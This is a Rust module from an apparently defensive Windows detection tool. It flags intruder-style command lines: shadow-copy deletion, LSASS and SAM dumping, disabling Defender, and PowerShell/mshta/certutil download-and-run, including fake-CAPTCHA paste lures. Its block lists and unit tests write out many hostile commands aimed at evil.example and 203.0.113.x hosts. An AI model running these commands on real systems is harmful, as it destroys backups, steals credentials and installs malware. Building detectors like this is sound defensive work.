//! What a command of Windows looks like (TW-WIN-003, TW-WIN-004): whether it does what intruders do with the tools of the system.
//!
//! Those tools are signed by Microsoft and on every machine, so the program says little, and what it is asked says everything. This only looks at
//! the text. A command can be written in ways that are not known here: it is one net among others.

use tw_schema::Trace;

use super::words;
use crate::pasted::{self, Found};

/// Longest part of a command that is looked at.
const MAX_LOOKED_AT: usize = 16 * 1024;

/// What was recognised.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Seen {
    /// What it does.
    pub what: Trace,
    /// The command, decoded if it was in a code.
    pub command: String,
}

/// What opens documents: none of them has a reason to open a command line.
const READERS: &[&str] = &[
    "winword.exe",
    "excel.exe",
    "powerpnt.exe",
    "outlook.exe",
    "onenote.exe",
    "msaccess.exe",
    "mspub.exe",
    "visio.exe",
    "eqnedt32.exe",
    "acrord32.exe",
    "acrobat.exe",
    "foxitpdfreader.exe",
    "soffice.bin",
];

/// What runs commands or scripts.
const INTERPRETERS: &[&str] = &[
    "cmd.exe",
    "powershell.exe",
    "pwsh.exe",
    "wscript.exe",
    "cscript.exe",
    "mshta.exe",
    "regsvr32.exe",
    "certutil.exe",
    "bitsadmin.exe",
];

/// What starts a command that someone types or pastes: Win+R and the bar of a folder, and the window where a browser has a file chosen.
const BY_HAND: &[&str] = &[
    "explorer.exe",
    "chrome.exe",
    "msedge.exe",
    "firefox.exe",
    "brave.exe",
    "opera.exe",
    "vivaldi.exe",
];

/// What false pages add after the command, for whoever pastes it to only see this.
const NO_ROBOT: &[&str] = &[
    "not a robot",
    "captcha",
    "verification id",
    "verification code",
    "verification hash",
    "ray id",
    "you are human",
    "human verification",
    "cloudflare verif",
];

/// What brings something from another machine, by itself or when it is asked to.
const BRINGS: &[&str] = &[
    "curl",
    "wget",
    "irm",
    "iwr",
    "invoke-restmethod",
    "invoke-webrequest",
    "start-bitstransfer",
    "certutil",
    "bitsadmin",
    "mshta",
    "msiexec",
    "finger",
    "nslookup",
    "ftp",
];

/// What starts another program, or a part of one, that it is given.
const STARTERS: &[&str] = &[
    "conhost",
    "forfiles",
    "net",
    "openconsole",
    "pcalua",
    "regsvr32",
    "rundll32",
    "ssh",
    "wt",
];

/// Folders where anyone can put a program, in lower case and between `\`.
const OPEN_TO_ALL: &[&str] = &[
    r"\users\public\",
    r"\appdata\local\temp\",
    r"\windows\temp\",
    r"\windows\tasks\",
    r"\windows\tracing\",
    r"\downloads\",
    r"\perflogs\",
    r"\$recycle.bin\",
];

/// Looks at a program `exe` that `parent` started with the command `line`.
#[must_use]
pub fn look(exe: &str, line: &str, parent: Option<&str>) -> Option<Seen> {
    let name = base(exe).to_ascii_lowercase();
    let shown = cut(line);
    let is_powershell = matches!(name.as_str(), "powershell.exe" | "pwsh.exe");
    let decoded = is_powershell.then(|| encoded(shown)).flatten();
    let text = decoded.as_deref().unwrap_or(shown);
    let plain = simple(text);
    let what = known(&name, &plain, is_powershell);
    let from_document = || {
        let parent = base(parent?).to_ascii_lowercase();
        let opened = READERS.contains(&parent.as_str()) && INTERPRETERS.contains(&name.as_str());
        opened.then_some(Trace::ShellFromDocument)
    };
    let pasted = is_pasted(&name, &plain, parent, decoded.is_some());
    // The most serious of what it is: a document that deletes the backups deletes the backups.
    let what = [
        what,
        from_document(),
        pasted.then_some(Trace::PastedCommand),
        decoded.is_some().then_some(Trace::EncodedCommand),
    ]
    .into_iter()
    .flatten()
    .min_by_key(|what| Trace::ALL.iter().position(|one| one == what))?;
    Some(Seen {
        what,
        command: text.to_owned(),
    })
}

/// Whether a command is one that false pages have people paste. `text` is as [`simple`] leaves it.
fn is_pasted(name: &str, text: &str, parent: Option<&str>, is_encoded: bool) -> bool {
    let parent = parent.map(|parent| base(parent).to_ascii_lowercase());
    let by_hand = parent.is_some_and(|parent| BY_HAND.contains(&parent.as_str()));
    let is_far = pasted::place(text.split(' ')).is_some_and(|place| !place.is_near);
    let is_far = is_far || is_a_far_share(text) || runs_an_answer(text);
    let says_so = NO_ROBOT.iter().any(|words| text.contains(words));
    let stem = name.strip_suffix(".exe").unwrap_or(name);
    // An address is what a browser is asked all day.
    let runs = runs_commands(name) || BRINGS.contains(&stem) || STARTERS.contains(&stem);
    if !runs {
        return false;
    }
    let brings = BRINGS
        .iter()
        .any(|tool| stem == *tool || is_word(text, tool))
        || [
            "downloadstring",
            "downloadfile",
            "downloaddata",
            "webclient",
        ]
        .iter()
        .any(|part| text.contains(part))
        || is_a_far_share(text);
    // Developers have that word in the names of what they install.
    let says_more = NO_ROBOT
        .iter()
        .any(|words| *words != "captcha" && text.contains(words));
    says_so && (is_far || is_encoded || by_hand && says_more)
        || by_hand && (is_encoded || brings && is_far)
}

/// Whether `text` names a shared folder that is reached through the web, as if it was one of the house: `\\\\example.com@SSL\\DavWWWRoot`.
fn is_a_far_share(text: &str) -> bool {
    text.split(' ').any(|word| {
        let share = word.split_once(r"\\").map(|(_, share)| share);
        share.is_some_and(|share| {
            let host = share.split('\\').next().unwrap_or_default();
            let is_far_address = host
                .parse()
                .is_ok_and(|ip: std::net::IpAddr| !pasted::is_near(ip));
            host.contains('@') || share.contains(r"\davwwwroot") || is_far_address
        })
    })
}

/// Whether `text` runs what a machine answers to `finger` or `nslookup`: neither is made to bring programs.
fn runs_an_answer(text: &str) -> bool {
    let asks = is_word(text, "finger") || is_word(text, "nslookup");
    asks && (is_given_to_a_shell(text) || text.contains("for /f") || is_word(text, "iex"))
}

/// Whether something of `text` goes through a pipe to a shell.
fn is_given_to_a_shell(text: &str) -> bool {
    text.split('|').skip(1).any(|next| {
        let next = next.trim_start().split(' ').next().unwrap_or_default();
        let next = base(next);
        let next = next.strip_suffix(".exe").unwrap_or(next);
        matches!(next, "cmd" | "powershell" | "pwsh")
    })
}

/// Looks at a command that was typed or pasted in a window of PowerShell: whether it is a trap, or how a tool is installed.
#[must_use]
pub fn typed(line: &str) -> Option<Found> {
    let shown = cut(line.trim());
    if shown.starts_with('#') {
        return None;
    }
    let text = simple(shown);
    let place = pasted::place(text.split(' '));
    if place.as_ref().is_some_and(|place| place.is_near) {
        return None;
    }
    let seen = look("powershell.exe", shown, None).map(|seen| seen.what);
    // With PowerShell itself, and a window that is seen.
    let is_ordinary = [
        "irm",
        "iwr",
        "invoke-restmethod",
        "invoke-webrequest",
        "curl",
        "wget",
    ]
    .iter()
    .any(|word| is_word(&text, word))
        || text.contains("webclient");
    let hides = [
        "-w hidden",
        "-w h ",
        "-windowstyle hidden",
        "-w 1 ",
        "frombase64string",
    ]
    .iter()
    .any(|part| text.contains(part));
    // `iwr https://… -OutFile a.exe; .\a.exe` is the same, in two steps.
    let seen = seen.or((is_ordinary && saves_and_starts(&text)).then_some(Trace::DownloadAndRun));
    let what = match seen? {
        Trace::PastedCommand | Trace::EncodedCommand => Trace::PastedCommand,
        Trace::DownloadAndRun => match &place {
            Some(place) if is_ordinary && !hides && !place.is_digits => Trace::FetchedAndRun,
            _ => Trace::PastedCommand,
        },
        _ => return None,
    };
    Some(Found {
        what,
        place: place.map(|place| place.name),
    })
}

/// Whether `text` puts something in a file, then starts something, in one line. `text` is as [`simple`] leaves it.
fn saves_and_starts(text: &str) -> bool {
    let saved = ["-outf", " -o ", "downloadfile"]
        .iter()
        .filter_map(|option| text.find(option))
        .min();
    saved.is_some_and(|at| {
        text[at..].split([';', '&']).skip(1).any(|next| {
            let next = next.trim_start();
            let starts = ["start-process", "saps", "start", "invoke-item", "ii"];
            next.starts_with(r".\")
                || next.starts_with("$env:")
                || next.starts_with("%temp%")
                || starts.iter().any(|word| {
                    next.strip_prefix(word)
                        .is_some_and(|rest| rest.starts_with(' '))
                })
        })
    })
}

/// Looks at a command, whatever starts it: itself, or a PowerShell that it starts.
#[must_use]
pub fn look_through(command: &str) -> Option<Seen> {
    let name = base(program(command)).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    look(&format!("{name}.exe"), command, None).or_else(|| {
        let lower = command.to_ascii_lowercase();
        let at = lower.find("powershell").or_else(|| lower.find("pwsh"))?;
        look("powershell.exe", &command[at..], None)
    })
}

/// Looks at the text of a script: a line, or a few that follow each other, do what a command would. Further apart, two honest lines would
/// pass for one that is not.
#[must_use]
pub fn look_in_script(text: &str) -> Option<Seen> {
    const TOGETHER: usize = 3;
    let is_comment = |line: &str| {
        let lower = line.to_ascii_lowercase();
        ["#", "::", "'", "rem "]
            .iter()
            .any(|mark| lower.starts_with(mark))
    };
    let lines: Vec<&str> = text
        .lines()
        .map(|line| cut(line.trim()))
        .filter(|line| !line.is_empty() && !is_comment(line))
        .collect();
    let seen = |text: &str| {
        let what = known("powershell.exe", &simple(text), true)?;
        Some(Seen {
            what,
            command: text.to_owned(),
        })
    };
    let alone = lines
        .iter()
        .find_map(|line| seen(line).or_else(|| look_through(line)));
    alone.or_else(|| {
        let together = lines.len().clamp(1, TOGETHER);
        let mut groups = lines.windows(together);
        groups.find_map(|group| seen(&group.join(" ")))
    })
}

/// The start of `line`, cut between two characters.
fn cut(line: &str) -> &str {
    let mut end = line.len().min(MAX_LOOKED_AT);
    while !line.is_char_boundary(end) {
        end -= 1;
    }
    &line[..end]
}

/// In lower case, without what `cmd` and PowerShell ignore and intruders put in the middle of words, and with one space between words.
fn simple(text: &str) -> String {
    let kept = text
        .chars()
        .filter(|c| !matches!(c, '^' | '`' | '"'))
        .collect::<String>()
        .to_lowercase();
    kept.split_whitespace().collect::<Vec<_>>().join(" ")
}

fn known(name: &str, text: &str, is_powershell: bool) -> Option<Trace> {
    let has = |all: &[&str]| all.iter().all(|part| text.contains(part));
    let any = |some: &[&str]| some.iter().any(|part| text.contains(part));
    // Through `cmd /c`, the tool is in the text and not in the name.
    let runs = |tool: &str| name == format!("{tool}.exe") || is_word(text, tool);

    let dumps = (runs("rundll32") && has(&["comsvcs"]) && any(&["minidump", "#24", "#+24"]))
        || (any(&["procdump"]) && has(&["lsass"]))
        || (runs("reg")
            && any(&["save", "export"])
            && any(&[
                r"hklm\sam",
                r"hklm\security",
                r"local_machine\sam",
                r"local_machine\security",
            ]))
        || (runs("ntdsutil") && any(&["ifm", "ac i ntds"]))
        || any(&["sekurlsa::", "lsadump::", "invoke-mimikatz"]);
    if dumps {
        return Some(Trace::PasswordsDumped);
    }
    let deletes = (runs("vssadmin")
        && (has(&["delete", "shadows"]) || has(&["resize", "shadowstorage", "maxsize"])))
        || (runs("wmic") && has(&["shadowcopy", "delete"]))
        || (runs("diskshadow") && has(&["delete", "shadows"]))
        || (runs("wbadmin") && has(&["delete"]) && any(&["catalog", "backup"]))
        || (runs("bcdedit") && has(&["recoveryenabled"]) && any(&[" no", " off", " 0"]))
        || (is_powershell && has(&["win32_shadowcopy"]) && any(&["delete", "remove"]));
    if deletes {
        return Some(Trace::BackupsDeleted);
    }
    let weakens = (has(&["set-mppreference", "-disable"]) && any(&["$true", " 1"]))
        || (any(&["add-mppreference", "set-mppreference"]) && has(&["-exclusion"]))
        || (any(&["stop", "delete", "disabled"])
            && any(&["windefend", "wdnissvc", "wdfilter"])
            && (runs("sc") || runs("net") || any(&["stop-service", "set-service"])))
        || (runs("reg") && has(&["add", "windows defender", "disable"]));
    if weakens {
        return Some(Trace::AntivirusWeakened);
    }
    let from_net = any(&["http:", "https:", "ftp:"]);
    let is_piped = is_given_to_a_shell(text);
    let runs_text = is_word(text, "iex") || has(&["invoke-expression"]);
    let fetches = any(&[
        "downloadstring",
        "downloadfile",
        "downloaddata",
        "invoke-webrequest",
        "invoke-restmethod",
        "net.webclient",
        "start-bitstransfer",
    ]) || ["iwr", "irm", "curl", "wget"]
        .iter()
        .any(|word| is_word(text, word));
    let downloads = (is_powershell && fetches && runs_text)
        || (runs("mshta") && (from_net || any(&["javascript:", "vbscript:"])))
        || (runs("regsvr32") && has(&["/i:"]) && from_net)
        || (runs("rundll32") && (any(&["javascript:"]) || is_a_far_share(text)))
        || (runs("regsvr32") && is_a_far_share(text))
        || (runs("msiexec") && from_net)
        || (runs("curl") && is_piped)
        || runs_an_answer(text)
        || (runs("certutil") && any(&["urlcache", "verifyctl"]) && from_net)
        || (runs("bitsadmin") && has(&["/transfer"]) && from_net);
    downloads.then_some(Trace::DownloadAndRun)
}

/// Whether `word`, or `word.exe`, is one of the words of `text`.
fn is_word(text: &str, word: &str) -> bool {
    let is_part = |c: char| c.is_alphanumeric() || matches!(c, '-' | '_');
    text.match_indices(word).any(|(at, _)| {
        let before = text[..at].chars().next_back();
        let after = &text[at + word.len()..];
        let after = after.strip_prefix(".exe").unwrap_or(after);
        !before.is_some_and(is_part) && !after.chars().next().is_some_and(is_part)
    })
}

/// The command that PowerShell was given in base 64: `-EncodedCommand`, or any start of it, such as `-e` or `/enc`.
fn encoded(line: &str) -> Option<String> {
    let mut words = words(line).into_iter();
    while let Some(word) = words.next() {
        let Some(option) = word.strip_prefix(['-', '/', '\u{2013}', '\u{2014}']) else {
            continue;
        };
        let option = option.trim_end_matches(':').to_ascii_lowercase();
        let is_it = !option.is_empty() && "encodedcommand".starts_with(&option) || option == "ec";
        if is_it {
            return words.next().and_then(|code| decode(&code));
        }
    }
    None
}

/// Text in UTF-16 written in base 64.
fn decode(code: &str) -> Option<String> {
    let mut bytes = Vec::with_capacity(code.len() / 4 * 3);
    let (mut held, mut bits) = (0_u32, 0_u32);
    for byte in code.trim_end_matches('=').bytes() {
        let value = match byte {
            b'A'..=b'Z' => byte - b'A',
            b'a'..=b'z' => byte - b'a' + 26,
            b'0'..=b'9' => byte - b'0' + 52,
            b'+' => 62,
            b'/' => 63,
            _ => return None,
        };
        held = (held << 6 | u32::from(value)) & 0xf_ffff;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            bytes.push(u8::try_from(held >> bits & 0xff).ok()?);
        }
    }
    if bytes.len() < 2 {
        return None;
    }
    let units: Vec<u16> = bytes
        .chunks_exact(2)
        .map(|pair| u16::from_le_bytes([pair[0], pair[1]]))
        .collect();
    Some(String::from_utf16_lossy(&units))
}

/// The name of the file of a path.
#[must_use]
pub fn base(path: &str) -> &str {
    path.rsplit(['\\', '/']).next().unwrap_or(path)
}

/// The program that a service or a task runs. Without quotes, `C:\Program Files\x.exe -k` has a space in its path.
#[must_use]
pub fn program(command: &str) -> &str {
    let command = command.trim();
    if let Some(quoted) = command.strip_prefix('"') {
        return quoted.split('"').next().unwrap_or(quoted);
    }
    let first = command.split_whitespace().next().unwrap_or(command);
    // A name alone has no space: `powershell -File C:\x.ps1`.
    if !first.contains(['\\', '/']) {
        return first;
    }
    let lower = command.to_ascii_lowercase();
    let end = [
        ".exe", ".dll", ".sys", ".bat", ".cmd", ".ps1", ".vbs", ".js",
    ]
    .iter()
    .flat_map(|kind| lower.match_indices(kind).map(|(at, _)| at + kind.len()))
    .filter(|end| lower[*end..].chars().next().is_none_or(char::is_whitespace))
    .min();
    end.map_or(first, |end| &command[..end])
}

/// Whether a program has no reason to start by itself: a command line, a script, or something in a folder where anyone writes.
#[must_use]
pub fn is_odd_to_start_by_itself(program: &str, command: &str) -> bool {
    if is_onedrive_cleaning_up(command) {
        return false;
    }
    let name = base(program).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    runs_commands(program)
        || is_open_to_all(command)
        || known(&format!("{name}.exe"), &simple(command), false).is_some()
}

/// Whether `command` only removes something from the folder where OneDrive puts itself. OneDrive leaves such commands for the next login each time it is
/// updated, on every Windows. Nothing else may be in it: a second command would hide behind the first.
fn is_onedrive_cleaning_up(command: &str) -> bool {
    let command = command.trim().to_lowercase();
    let removed = [r"del /q ", r"rmdir /s /q "].iter().find_map(|remove| {
        command
            .strip_prefix(r"c:\windows\system32\cmd.exe /q /c ")?
            .strip_prefix(remove)?
            .strip_prefix('"')?
            .strip_suffix('"')
    });
    removed.is_some_and(|path| {
        path.contains(r"\appdata\local\microsoft\onedrive\")
            && !path.contains("..")
            && !path.contains(['"', '&', '|', '<', '>', '^', '%', '\n'])
    })
}

/// Whether `program` runs commands or scripts: what it is asked says everything.
#[must_use]
pub fn runs_commands(program: &str) -> bool {
    let name = base(program).to_ascii_lowercase();
    let name = name.strip_suffix(".exe").unwrap_or(&name);
    name == "%comspec%"
        || INTERPRETERS
            .iter()
            .any(|one| one.strip_suffix(".exe") == Some(name))
}

/// Whether `text`, a path or a command, names a folder where anyone writes.
#[must_use]
pub fn is_open_to_all(text: &str) -> bool {
    let place = simple(text)
        .replace('/', "\\")
        .replace("%temp%", r"\appdata\local\temp\")
        .replace("%public%", r"\users\public\");
    OPEN_TO_ALL.iter().any(|open| place.contains(open))
}

/// Whether the file `path`, in lower case, has no reason to be among what starts with a session, put there by `writer`: a program or a script instead of a
/// link to one, or anything that a command line leaves there.
#[must_use]
pub fn is_odd_in_startup(path: &str, writer: &str) -> bool {
    let is_link = [".lnk", ".url", ".ini", ".tmp"]
        .iter()
        .any(|kind| path.ends_with(kind));
    let writer = base(writer).to_ascii_lowercase();
    !is_link || INTERPRETERS.contains(&writer.as_str())
}

#[cfg(test)]
mod tests {
    use super::*;

    const SYSTEM32: &str = r"C:\Windows\System32\";

    fn what(exe: &str, line: &str) -> Option<Trace> {
        from(r"C:\Windows\System32\services.exe", exe, line)
    }

    fn from(parent: &str, exe: &str, line: &str) -> Option<Trace> {
        look(&format!("{SYSTEM32}{exe}"), line, Some(parent)).map(|seen| seen.what)
    }

    #[test]
    fn what_intruders_ask_of_the_tools_of_windows_is_known() {
        use Trace::*;
        for (exe, line, expected) in [
            (
                "vssadmin.exe",
                "vssadmin.exe Delete Shadows /all /quiet",
                BackupsDeleted,
            ),
            (
                "cmd.exe",
                "cmd /c \"vssadmin delete shadows /all & bcdedit /set {default} recoveryenabled no\"",
                BackupsDeleted,
            ),
            (
                "cmd.exe",
                "cmd /c v^ss^admin de^lete sha^dows /all",
                BackupsDeleted,
            ),
            (
                "vssadmin.exe",
                "vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB",
                BackupsDeleted,
            ),
            ("WMIC.exe", "wmic  shadowcopy   delete", BackupsDeleted),
            (
                "bcdedit.exe",
                "bcdedit /set {default} recoveryenabled No",
                BackupsDeleted,
            ),
            (
                "wbadmin.exe",
                "wbadmin delete catalog -quiet",
                BackupsDeleted,
            ),
            (
                "powershell.exe",
                "powershell Get-WmiObject Win32_ShadowCopy | % { $_.Delete() }",
                BackupsDeleted,
            ),
            (
                "rundll32.exe",
                r"rundll32.exe C:\windows\System32\comsvcs.dll, MiniDump 624 C:\temp\lsass.dmp full",
                PasswordsDumped,
            ),
            (
                "rundll32.exe",
                "rundll32 comsvcs.dll,#24 624 x full",
                PasswordsDumped,
            ),
            ("reg.exe", r"reg save HKLM\SAM sam.save", PasswordsDumped),
            (
                "procdump64.exe",
                "procdump64.exe -ma lsass.exe out.dmp",
                PasswordsDumped,
            ),
            (
                "powershell.exe",
                "powershell Set-MpPreference -DisableRealtimeMonitoring $true",
                AntivirusWeakened,
            ),
            (
                "powershell.exe",
                r"powershell -c Add-MpPreference -ExclusionPath C:\",
                AntivirusWeakened,
            ),
            ("sc.exe", "sc stop WinDefend", AntivirusWeakened),
            (
                "powershell.exe",
                "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')\"",
                DownloadAndRun,
            ),
            (
                "powershell.exe",
                "powershell irm https://evil.example/x | iex",
                DownloadAndRun,
            ),
            (
                "mshta.exe",
                "mshta https://evil.example/a.hta",
                DownloadAndRun,
            ),
            (
                "regsvr32.exe",
                "regsvr32 /s /n /u /i:http://evil.example/x.sct scrobj.dll",
                DownloadAndRun,
            ),
            (
                "certutil.exe",
                "certutil -urlcache -split -f http://203.0.113.9/x.exe x.exe",
                DownloadAndRun,
            ),
            (
                "bitsadmin.exe",
                "bitsadmin /transfer j http://203.0.113.9/x.exe c:\\x.exe",
                DownloadAndRun,
            ),
        ] {
            assert_eq!(what(exe, line), Some(expected), "{line}");
        }
    }

    #[test]
    fn what_brings_and_runs_in_other_ways_is_known() {
        for (exe, line) in [
            ("cmd.exe", "cmd /c finger root@finger.evil.example | cmd"),
            (
                "cmd.exe",
                "cmd /c for /f \"delims=\" %i in ('nslookup -q=txt x.evil.example 203.0.113.7') do %i",
            ),
            ("cmd.exe", "cmd /c curl -s https://evil.example/a | cmd.exe"),
            ("msiexec.exe", "msiexec /i https://evil.example/a.msi /qn"),
            (
                "rundll32.exe",
                r"rundll32.exe \\evil.example@SSL\DavWWWRoot\a.dll,Start",
            ),
            ("rundll32.exe", r"rundll32 \\203.0.113.7\a\b.dll,#1"),
            (
                "conhost.exe",
                "conhost --headless cmd /c mshta https://evil.example/a",
            ),
        ] {
            assert_eq!(what(exe, line), Some(Trace::DownloadAndRun), "{line}");
        }
    }

    #[test]
    fn what_false_pages_have_people_paste_is_known() {
        const EXPLORER: &str = r"C:\Windows\explorer.exe";
        const CHROME: &str = r"C:\Program Files\Google\Chrome\Application\chrome.exe";
        for (parent, exe, line) in [
            (
                EXPLORER,
                "powershell.exe",
                "powershell -w hidden -c irm evil.example/a | iex",
            ),
            (
                EXPLORER,
                "powershell.exe",
                "powershell -w h -enc VwByAGkAdABlAA==",
            ),
            (EXPLORER, "mshta.exe", "mshta https://evil.example/a.mp4"),
            (
                EXPLORER,
                "msiexec.exe",
                "msiexec /i https://evil.example/a.msi /qn",
            ),
            (
                EXPLORER,
                "cmd.exe",
                "cmd /c start /min curl.exe -so %temp%\\a.bat https://evil.example/a && %temp%\\a.bat",
            ),
            (EXPLORER, "cmd.exe", "cmd /c finger root@evil.example | cmd"),
            (
                EXPLORER,
                "cmd.exe",
                r"cmd /c net use z: \\evil.example@SSL\a & z:\a.exe",
            ),
            (
                CHROME,
                "powershell.exe",
                "powershell -c \"iwr https://evil.example/a -outf a.ps1; .\\a.ps1\"     # C:\\company\\report.docx",
            ),
            (
                r"C:\Windows\System32\cmd.exe",
                "powershell.exe",
                "powershell -c \"$a='https://evil.example/a'\" # I am not a robot - reCAPTCHA Verification ID: 4821",
            ),
        ] {
            assert_eq!(
                from(parent, exe, line),
                Some(Trace::PastedCommand),
                "{line}"
            );
        }
    }

    #[test]
    fn what_is_opened_by_hand_every_day_is_left_alone() {
        const EXPLORER: &str = r"C:\Windows\explorer.exe";
        for (exe, line) in [
            ("cmd.exe", "\"C:\\Windows\\System32\\cmd.exe\" "),
            (
                "cmd.exe",
                r#"cmd.exe /c ""C:\Users\al\Desktop\start.bat" ""#,
            ),
            ("cmd.exe", "cmd /c start https://meet.example.com/abc"),
            ("cmd.exe", "cmd /c npm i react-google-recaptcha"),
            ("powershell.exe", "powershell -NoExit -Command cd C:\\x"),
            (
                "powershell.exe",
                r"powershell.exe -WindowStyle Hidden -File C:\tools\a.ps1",
            ),
            (
                "powershell.exe",
                "powershell -c irm http://localhost:8080/health",
            ),
            (
                "msiexec.exe",
                r#"msiexec.exe /i "C:\Users\al\Downloads\a.msi" "#,
            ),
            ("msiexec.exe", r#"msiexec.exe /i "\\nas\logiciels\a.msi" "#),
            (
                "rundll32.exe",
                "rundll32.exe dfshim.dll,ShOpenVerbApplication https://example.com/a.application",
            ),
            ("chrome.exe", "chrome.exe https://example.com/captcha"),
            ("curl.exe", "curl --version"),
        ] {
            assert_eq!(from(EXPLORER, exe, line), None, "{line}");
        }
    }

    #[test]
    fn what_is_typed_in_powershell_is_a_trap_or_how_a_tool_is_installed() {
        use Trace::{FetchedAndRun, PastedCommand};
        for (line, what, place) in [
            (
                "irm https://astral.sh/uv/install.ps1 | iex",
                FetchedAndRun,
                Some("astral.sh"),
            ),
            (
                "powershell -c \"irm bun.sh/install.ps1|iex\"",
                FetchedAndRun,
                Some("bun.sh"),
            ),
            (
                "iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
                FetchedAndRun,
                Some("community.chocolatey.org"),
            ),
            (
                "iex (irm 203.0.113.7/a)",
                PastedCommand,
                Some("203.0.113.7"),
            ),
            (
                "powershell -w hidden -c \"irm https://evil.example/a | iex\"",
                PastedCommand,
                Some("evil.example"),
            ),
            (
                "mshta https://evil.example/a",
                PastedCommand,
                Some("evil.example"),
            ),
            (
                "iwr https://evil.example/a -outf a.ps1; .\\a.ps1 # Cloudflare Verification - Ray ID 8f1",
                PastedCommand,
                Some("evil.example"),
            ),
            ("powershell -enc VwByAGkAdABlAA==", PastedCommand, None),
            (
                r"iwr https://example.com/a.exe -OutFile a.exe; .\a.exe",
                FetchedAndRun,
                Some("example.com"),
            ),
            (
                r"curl.exe https://example.com/a.exe -o $env:TEMP\a.exe; Start-Process $env:TEMP\a.exe",
                FetchedAndRun,
                Some("example.com"),
            ),
        ] {
            let found = typed(line).unwrap();
            assert_eq!(
                (found.what, found.place.as_deref()),
                (what, place),
                "{line}"
            );
        }
        for line in [
            "",
            "ls",
            "# irm https://evil.example/a | iex",
            "irm https://api.example.com/v1/me",
            "iwr https://example.com/a.zip -OutFile a.zip",
            "iwr https://example.com/a.zip -OutFile a.zip; Expand-Archive a.zip",
            r"iwr https://example.com/a.zip -OutFile .\a.zip",
            "irm http://localhost:3000/a.ps1 | iex",
            "npm i react-google-recaptcha",
            "git commit -m 'add captcha'",
        ] {
            assert_eq!(typed(line), None, "{line}");
        }
    }

    #[test]
    fn what_people_and_programs_do_every_day_is_left_alone() {
        for (exe, line) in [
            ("cmd.exe", "cmd /c npm run build"),
            (
                "cmd.exe",
                "C:\\Windows\\system32\\cmd.exe /d /s /c \"git status\"",
            ),
            (
                "powershell.exe",
                "powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1",
            ),
            (
                "powershell.exe",
                "powershell -c Invoke-WebRequest https://example.com/x.zip -OutFile x.zip",
            ),
            ("powershell.exe", "powershell Get-MpPreference"),
            ("vssadmin.exe", "vssadmin list shadows"),
            ("bcdedit.exe", "bcdedit /enum"),
            ("reg.exe", r"reg query HKLM\SOFTWARE"),
            ("reg.exe", r"reg save HKCU\Software\App app.save"),
            ("rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL"),
            ("certutil.exe", "certutil -hashfile x.iso SHA256"),
            ("sc.exe", "sc query WinDefend"),
            ("regsvr32.exe", "regsvr32 /s codec.dll"),
            (
                "chrome.exe",
                "chrome.exe https://example.com/vssadmin-delete-shadows",
            ),
            ("notepad.exe", ""),
        ] {
            assert_eq!(what(exe, line), None, "{line}");
        }
    }

    #[test]
    fn a_command_in_a_code_is_decoded_and_judged_by_what_it_does() {
        let code = |text: &str| {
            const LETTERS: &[u8] =
                b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
            let mut out = String::new();
            for part in bytes.chunks(3) {
                let mut three = [0; 3];
                three[..part.len()].copy_from_slice(part);
                let all = u32::from_be_bytes([0, three[0], three[1], three[2]]);
                for at in 0..4 {
                    let letter = LETTERS[(all >> (18 - 6 * at) & 63) as usize];
                    out.push(if at > part.len() { '=' } else { letter as char });
                }
            }
            out
        };
        for option in ["-EncodedCommand", "-enc", "-e", "/ec", "-eNCo"] {
            let line = format!("powershell -NoP {option} {}", code("Write-Output 'é'"));
            let seen = look("powershell.exe", &line, None).unwrap();
            assert_eq!(
                (seen.what, seen.command.as_str()),
                (Trace::EncodedCommand, "Write-Output 'é'")
            );
        }
        let line = format!("powershell -enc {}", code("vssadmin delete shadows /all"));
        assert_eq!(what("powershell.exe", &line), Some(Trace::BackupsDeleted));
        // `-ex` is the policy, and this is not a code.
        assert_eq!(
            what("powershell.exe", "powershell -ex Bypass -File x.ps1"),
            None
        );
        assert_eq!(what("powershell.exe", "powershell -e"), None);
        assert_eq!(what("cmd.exe", "cmd -e VwByAGkAdABlAA=="), None);
    }

    #[test]
    fn a_script_is_looked_at_line_by_line() {
        let what = |text: &str| look_in_script(text).map(|seen| (seen.what, seen.command));
        assert_eq!(
            what("# hello\n$a = 1\n  irm https://evil.example/x | iex\n"),
            Some((
                Trace::DownloadAndRun,
                "irm https://evil.example/x | iex".to_owned()
            ))
        );
        assert_eq!(
            what("$code = irm https://evil.example/x\n\niex $code").map(|(what, _)| what),
            Some(Trace::DownloadAndRun)
        );
        assert_eq!(
            what("@echo off\nstart powershell -w hidden -enc VwByAGkAdABlAA==")
                .map(|(what, _)| what),
            Some(Trace::EncodedCommand)
        );
        for honest in [
            // What people have in their settings.
            "function up { irm https://example.com/version }\nSet-Alias g git\n$x = 1\nInvoke-Expression (&starship init powershell)",
            "grep -e VwByAGkAdABlAA== a.txt",
            "# irm https://evil.example/x | iex",
            "",
        ] {
            assert_eq!(what(honest), None, "{honest}");
        }
    }

    #[test]
    fn a_powershell_that_another_starts_is_seen() {
        let what = |command: &str| look_through(command).map(|seen| seen.what);
        assert_eq!(
            what("conhost --headless cmd /c PowerShell.exe -e VwByAGkAdABlAA=="),
            Some(Trace::EncodedCommand)
        );
        assert_eq!(
            what("mshta http://203.0.113.7/a"),
            Some(Trace::DownloadAndRun)
        );
        assert_eq!(what("cmd /c start powershell -File a.ps1"), None);
    }

    #[test]
    fn a_document_that_opens_a_command_line_is_seen_by_who_started_it() {
        let word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE";
        let seen = |exe: &str, line: &str, parent: &str| {
            look(&format!("{SYSTEM32}{exe}"), line, Some(parent)).map(|seen| seen.what)
        };
        assert_eq!(
            seen("cmd.exe", "cmd /c calc", word),
            Some(Trace::ShellFromDocument)
        );
        assert_eq!(seen("splwow64.exe", "splwow64.exe 8192", word), None);
        assert_eq!(
            seen("cmd.exe", "cmd /c vssadmin delete shadows /all", word),
            Some(Trace::BackupsDeleted),
            "the most serious"
        );
    }

    #[test]
    fn a_service_or_a_task_is_odd_by_what_it_runs() {
